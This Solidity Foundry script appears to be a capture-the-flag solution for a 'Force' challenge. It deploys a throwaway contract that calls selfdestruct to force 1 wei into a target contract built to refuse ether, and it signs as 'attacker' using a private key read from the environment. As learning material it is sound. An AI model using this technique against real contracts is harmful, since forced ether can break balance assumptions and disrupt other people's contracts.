// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Script} from "forge-std/Script.sol";
import "forge-std/console.sol";
import {Force} from "../src/Force.sol";

contract ForceSolution is Script {

    function run() public {
        uint256 privateKey = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(privateKey);
        vm.startBroadcast(attacker);
        new Intermediatary{value : 1 wei }(payable(0x9F166946663825b8Be838CEAbC338edFCf405260));
    }
}

contract Intermediatary{
    constructor(address payable _forceAddress) payable{
        selfdestruct(_forceAddress);
    }
}